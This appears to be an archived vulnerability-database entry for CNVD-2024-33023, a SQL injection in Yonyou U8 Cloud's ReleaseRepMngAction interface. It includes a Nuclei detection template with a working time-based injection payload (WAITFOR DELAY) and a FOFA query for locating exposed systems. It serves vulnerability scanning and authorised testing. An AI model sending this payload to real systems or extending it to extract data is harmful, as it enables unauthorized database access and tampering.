---
title: 'CNVD-2024-33023: UFIDA U8 Cloud - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友U8 Cloud
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2024/CNVD-2024-33023.yaml
biupoc_url: https://poc.biu.life/ti/fq0dwFXzydaAdfcXhbXRUYQ8QBpSUaYHTTckKi4Wajxdtx1ZHfM73jN9LwttCDBfs5j5VDsG0ebLJdtvCQ5pHhKYCxMhQew
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-33023
- https://s4e.io/tools/ufida-u8-cloud-sql-injection-cnvd-2024-33023
- https://pentest-tools.com/vulnerabilities-exploits/ufida-u8-cloud-sql-injection-cnvd-2024-33023_26054
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-Cloud%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ReleaseRepMngAction%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0(CNVD-2024-33023).md
- https://blog.csdn.net/weixin_43263566/article/details/141507368
- https://github.com/wy876/POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-Cloud%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ReleaseRepMngAction%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0(CNVD-2024-33023).md
- https://ddpoc.com/DVB-2024-8619.html
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
---

# CNVD-2024-33023: UFIDA U8 Cloud - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fq0dwFXzydaAdfcXhbXRUYQ8QBpSUaYHTTckKi4Wajxdtx1ZHfM73jN9LwttCDBfs5j5VDsG0ebLJdtvCQ5pHhKYCxMhQew) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友U8 Cloud
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The UFIDA U8 Cloud system interface ReleaseRepMngAction has a SQL injection vulnerability, which allows an attacker to manipulate the database through a maliciously constructed SQL statement, resulting in data leaks, tampering or destruction, and seriously threatening system security.

## PoC

```yaml
id: CNVD-2024-33023

info:
  name: UFIDA U8 Cloud - SQL Injection
  author: s4e-io
  severity: high
  description: |
    The UFIDA U8 Cloud system interface ReleaseRepMngAction has a SQL injection vulnerability, which allows an attacker to manipulate the database through a maliciously constructed SQL statement, resulting in data leaks, tampering or destruction, and seriously threatening system security.
  reference:
    - https://cap.oyg.cn/detail/431168
    - https://github.com/wy876/POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-Cloud%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ReleaseRepMngAction%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0(CNVD-2024-33023).md
  metadata:
    verified: true
    max-request: 1
    fofa-query: title=="U8C"
  tags: cnvd,cnvd2024,yonyou,u8-cloud,sqli,time-based-sqli,vuln

http:
  - raw:
      - |
        @timeout: 20s
        GET /service/~iufo/com.ufida.web.action.ActionServlet?action=nc.ui.iufo.release.ReleaseRepMngAction&method=updateDelFlag&TableSelectedID=1%27);WAITFOR+DELAY+%270:0:6%27-- HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'duration>=6'
          - 'status_code == 200'
          - 'contains(body,"iUFO")'
          - 'contains(content_type,"text/html")'
        condition: and
# digest: 4a0a004730450220063ee6467388af8e7074764504d625678d309deffacb954627f149952aa224e5022100ba8fbec2bcc4f8ac4b21f3d2960d2493317f5d7243bd444ef573a271b66e0bcc:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2024-33023-ufida-u8-cloud-sql-injection.yaml`](../../pocs/2025/2025_cnvd-2024-33023-ufida-u8-cloud-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2024/CNVD-2024-33023.yaml
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-33023
- https://s4e.io/tools/ufida-u8-cloud-sql-injection-cnvd-2024-33023
- https://pentest-tools.com/vulnerabilities-exploits/ufida-u8-cloud-sql-injection-cnvd-2024-33023_26054
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-Cloud%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ReleaseRepMngAction%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0(CNVD-2024-33023).md
- https://blog.csdn.net/weixin_43263566/article/details/141507368
- https://github.com/wy876/POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-Cloud%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ReleaseRepMngAction%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0(CNVD-2024-33023).md
- https://ddpoc.com/DVB-2024-8619.html
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
